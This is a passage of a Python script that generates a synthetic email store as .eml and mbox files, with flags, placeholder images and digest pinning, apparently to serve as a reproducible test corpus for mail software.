        data, _ = fold(store, rng, "plain", ME, [other], [], "Re: " + rng.choice(SUBJECTS["en"]), date, "en",
                       body_text(rng, "en", other, ME[0], 2))
        add("Drafts", date, data, ["seen"])
    return store


def mbox(entries):
    out = []
    for date, data in entries:
        lines = data.replace(b"\r\n", b"\n").split(b"\n")
        out.append(b"From MAILER-DAEMON " + date.astimezone(timezone.utc).strftime("%a %b %d %H:%M:%S %Y").encode() + b"\n")
        for line in lines:
            if line.lstrip(b">").startswith(b"From "):
                line = b">" + line
            out.append(line + b"\n")
    return b"".join(out)


def files(set_name):
    store = build(set_name)
    out, flags = {}, {}
    per_folder = {f: [] for f in FOLDERS}
    counters = {f: 0 for f in FOLDERS}
    # Files are numbered in date order within each folder, so a directory listing reads oldest first.
    for folder, date, data, fl in sorted(store.messages, key=lambda m: (FOLDERS.index(m[0]), m[1].astimezone(timezone.utc), m[2])):
        counters[folder] += 1
        name = f"{folder}/{counters[folder]:05d}.eml"
        out[name] = data
        per_folder[folder].append((date, data))
        if fl:
            flags[name] = fl
    for folder in FOLDERS:
        out[f"{folder}.mbox"] = mbox(per_folder[folder])
    out["flags.json"] = (json.dumps(flags, indent=0, sort_keys=True) + "\n").encode()
    for n in range(6):
        out[f"remote/banner-{n}.png"] = banner_png(n)
    for n in range(12):
        out[f"remote/chart-{n}.png"] = chart_png(n)
    return out


def digest(out):
    h = hashlib.sha256()
    for name in sorted(out):
        h.update(name.encode() + b"\0" + hashlib.sha256(out[name]).digest())
    return h.hexdigest()


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("dir", nargs="?")
    ap.add_argument("--set", choices=sorted(SETS))
    ap.add_argument("--check", action="store_true", help="only say whether <dir> holds exactly this store")
    ap.add_argument("--pin", action="store_true", help="rewrite HASHES from what this generator writes now")
    args = ap.parse_args()
    if args.pin:
        HASHES.write_text("".join(f"{name} {digest(files(name))}\n" for name in sorted(SETS)))
        print(HASHES.read_text(), end="")
        return
    if not args.dir or not args.set:
        ap.error("a directory and --set are needed")
    root = Path(args.dir)
    out = files(args.set)
    pinned = dict(l.split() for l in HASHES.read_text().splitlines()) if HASHES.is_file() else {}
    if pinned.get(args.set) != digest(out):
        # Another Python's email package may write other bytes; every entry must read the same corpus.
        print(f"this generator writes a {args.set} store with digest {digest(out)}, HASHES pins {pinned.get(args.set)}",
              file=sys.stderr)
        sys.exit(1)
    on_disk = {str(p.relative_to(root)) for p in root.rglob("*") if p.is_file()} if root.is_dir() else set()
    extra = sorted(on_disk - set(out))
    if args.check:
        stale = sorted(n for n, d in out.items() if not (root / n).is_file() or (root / n).read_bytes() != d)
        if stale or extra:
            print(f"{root}: not the {args.set} store: {len(stale)} differ, {len(extra)} extra", file=sys.stderr)
            sys.exit(1)
    else:
        if extra:
            # A store with other messages in it would mix two corpora; the generator never deletes.
            print(f"{root}: holds {len(extra)} files this store does not (first: {extra[0]}); write into an empty directory",
                  file=sys.stderr)
            sys.exit(1)
        for name, data in out.items():
            path = root / name
            path.parent.mkdir(parents=True, exist_ok=True)
            if not path.is_file() or path.read_bytes() != data:
                path.write_bytes(data)
    counts = {f: sum(1 for n in out if n.startswith(f + "/")) for f in FOLDERS}
    print(f"{root}: {args.set} store, {sum(counts.values())} messages {counts}, "
          f"{sum(len(d) for d in out.values()) / 1e6:.1f} MB, digest {digest(out)}")


if __name__ == "__main__":
    main()
